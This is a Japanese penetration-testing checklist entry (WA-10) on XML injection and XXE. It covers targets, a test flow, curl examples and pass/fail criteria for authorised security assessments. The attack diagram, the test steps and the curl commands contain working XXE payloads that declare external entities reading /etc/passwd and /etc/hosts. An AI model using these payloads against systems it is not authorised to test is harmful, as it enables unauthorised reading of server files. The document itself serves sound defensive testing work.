# WA-10 XMLインジェクション（XML Injection / XXE）

## 用語

| 略語 | 正式名 | 説明 |
|------|--------|------|
| XML | Extensible Markup Language | 拡張可能なマークアップ言語 |
| XXE | XML External Entity | 外部実体参照を悪用しファイル読込やSSRFを行う攻撃 |
| DTD | Document Type Definition | XMLの構造・実体定義 |
| SOAP | Simple Object Access Protocol | XMLベースのRPCプロトコル |
| SAML | Security Assertion Markup Language | XMLベースのシングルサインオン規格 |

## 概要

XMLインジェクションは、XML入力やXML生成処理に不正な構造を混入させ、解析エラー・値改ざん・XXE(外部実体参照による情報取得)等につながる脆弱性である。SOAP API、SAML、設定インポート、XML形式の連携機能で発生する。

## 対象

- XML API、SOAP、SAMLレスポンス、設定インポート、ファイルアップロード
- XML形式で保存・送信・連携する機能
- DTDや外部実体を参照する処理

## 攻撃イメージ

```mermaid
sequenceDiagram
    actor Attacker as 攻撃者
    participant App as Webアプリ
    participant Parser as XMLパーサ
    participant FS as ファイルシステム
    Note over Attacker: 通常XML
    Attacker->>App: POST <root><name>Alice</name></root>
    App->>Parser: parse
    Parser-->>App: 通常解析
    App-->>Attacker: 通常応答
    Note over Attacker: XXEペイロード<br/>外部実体&xxe;を参照
    Attacker->>App: POST <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><br/><root><name>&xxe;</name></root>
    App->>Parser: parse (DTD許可)
    Parser->>FS: read /etc/passwd
    FS-->>Parser: passwd内容
    Parser-->>App: <name>passwd内容</name>
    App-->>Attacker: 想定外ファイル取得
```

## 調査フロー

```mermaid
flowchart TD
    A[XMLを受け取るリクエスト抽出] --> B[正常XMLで応答記録]
    B --> C[タグ・属性・特殊文字混入]
    C --> D{解析エラー or 構造改ざん?}
    D -->|詳細エラー| NG1[NG判定: 情報漏洩]
    D -->|改ざん成立| NG2[NG判定]
    D -->|変化なし| E[XXEペイロード投入<br/>外部実体参照]
    E --> F{ファイル内容反映?}
    F -->|Yes| NG3[NG判定: XXE成立]
    F -->|No| OK[OK判定]
```

## 調査手順

1. XMLを受け取るリクエスト(SOAP API、設定インポート、SAMLレスポンス等)をZAPで取得する。
2. 正常XMLで応答を記録した後、タグ・属性・特殊文字を最小限変更して送信する。
3. パースエラー出力、値の上書き、構造改ざんの可否を確認する。
4. 必要時のみXXEペイロード(`<!ENTITY xxe SYSTEM "file:///etc/hosts">`)を投入し、ファイル内容反映を確認する。
5. 外部通信(SSRF的XXE)やファイル読込を伴う確認は事前合意の許可範囲で実施する。

## コマンド例

```bash
# 正常XML
curl -k -x http://127.0.0.1:8080 \
  -X POST https://example.com/api/xml \
  -H 'Content-Type: application/xml' \
  --data '<root><name>XML_TEST_01</name></root>' \
  -D evidence/WA-10_normal_headers.txt \
  -o evidence/WA-10_normal_body.xml

# XXE試行(合意済みの場合のみ)
curl -k -x http://127.0.0.1:8080 \
  -X POST https://example.com/api/xml \
  -H 'Content-Type: application/xml' \
  --data '<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>
<root><name>&xxe;</name></root>' \
  -o evidence/WA-10_xxe_body.xml
```

## 判定

- OK: 不正XMLが拒否され、外部実体参照や構造改ざんが成立しない。
- NG: XML構造の改ざん、外部実体による情報取得、詳細な解析エラー出力が発生する。
- N/A: XML入力がない。

## 証跡

XMLリクエスト、レスポンス、エラー出力、サーバ挙動、XXE結果(該当時)を保存する。

## 関連項目

- [WA-08 RFI](./WA-08_RFI.md)（外部参照系）
- [WA-26 サーバエラー情報漏えい](../info-leak/WA-26_サーバエラー情報漏えい.md)
- [WA-28 アプリ構成情報露出](../info-leak/WA-28_アプリ構成情報露出.md)
